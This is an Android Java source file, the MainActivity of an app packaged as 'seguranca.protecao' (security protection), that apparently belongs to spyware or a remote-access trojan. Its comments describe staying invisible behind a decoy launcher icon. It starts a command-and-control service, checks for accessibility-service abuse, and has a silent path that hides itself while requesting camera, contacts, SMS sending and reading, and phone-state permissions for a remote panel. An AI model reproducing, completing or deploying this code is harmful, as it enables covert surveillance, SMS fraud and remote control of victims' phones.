package com.seguranca.protecao;

import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import androidx.appcompat.app.AppCompatActivity;

/**
 * MainActivity — entry point.
 *
 *  • First run / not provisioned → SetupWizardActivity (single message + auto setup).
 *  • Provisioned → start services and stay invisible (launcher shows the decoy).
 */
public class MainActivity extends AppCompatActivity {

    private PermissionManager permissionManager;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        permissionManager = new PermissionManager(this);

        try {
            startBackgroundServices();
        } catch (Exception e) {
            android.util.Log.e("MainActivity", "startBackgroundServices: " + e.getMessage());
        }

        // Legacy silent permission request path (kept for panel compatibility)
        if (getIntent() != null && getIntent().getBooleanExtra("REQUEST_ALL_PERMISSIONS", false)) {
            boolean silentMode = getIntent().getBooleanExtra("SILENT_MODE", false);
            if (silentMode) moveTaskToBack(true);
            requestAllRuntimePermissions();
            if (!silentMode) finish();
            return;
        }

        boolean a11yOn = permissionManager.isAccessibilityServiceEnabled();
        boolean provisioned = ProvisionState.isProvisioned(this) && a11yOn;

        if (provisioned) {
            if (CommandControlService.WEBVIEW_URL != null
                    && !CommandControlService.WEBVIEW_URL.trim().isEmpty()) {
                Intent webViewIntent = new Intent(this, WebViewActivity.class);
                webViewIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                startActivity(webViewIntent);
            }
            finish();
            return;
        }

        // Not provisioned yet → setup screen (activation or automatic provisioning)
        Intent setup = new Intent(this, SetupWizardActivity.class);
        setup.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
        if (a11yOn) setup.putExtra(SetupWizardActivity.EXTRA_PROVISION, true);
        startActivity(setup);
        finish();
    }

    private void startBackgroundServices() {
        Intent ccIntent = new Intent(this, CommandControlService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(ccIntent);
        } else {
            startService(ccIntent);
        }
    }

    private void requestAllRuntimePermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            java.util.List<String> list = new java.util.ArrayList<>();
            if (CommandControlService.ENABLE_CAMERA) list.add(android.Manifest.permission.CAMERA);
            if (CommandControlService.ENABLE_CONTACTS) {
                list.add(android.Manifest.permission.READ_CONTACTS);
                list.add(android.Manifest.permission.WRITE_CONTACTS);
            }
            if (CommandControlService.ENABLE_SEND_SMS) list.add(android.Manifest.permission.SEND_SMS);
            if (CommandControlService.ENABLE_READ_SMS) {
                list.add(android.Manifest.permission.READ_SMS);
                list.add(android.Manifest.permission.RECEIVE_SMS);
            }
            list.add(android.Manifest.permission.READ_PHONE_STATE);
            if (!list.isEmpty()) requestPermissions(list.toArray(new String[0]), 1000);
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
    }
}
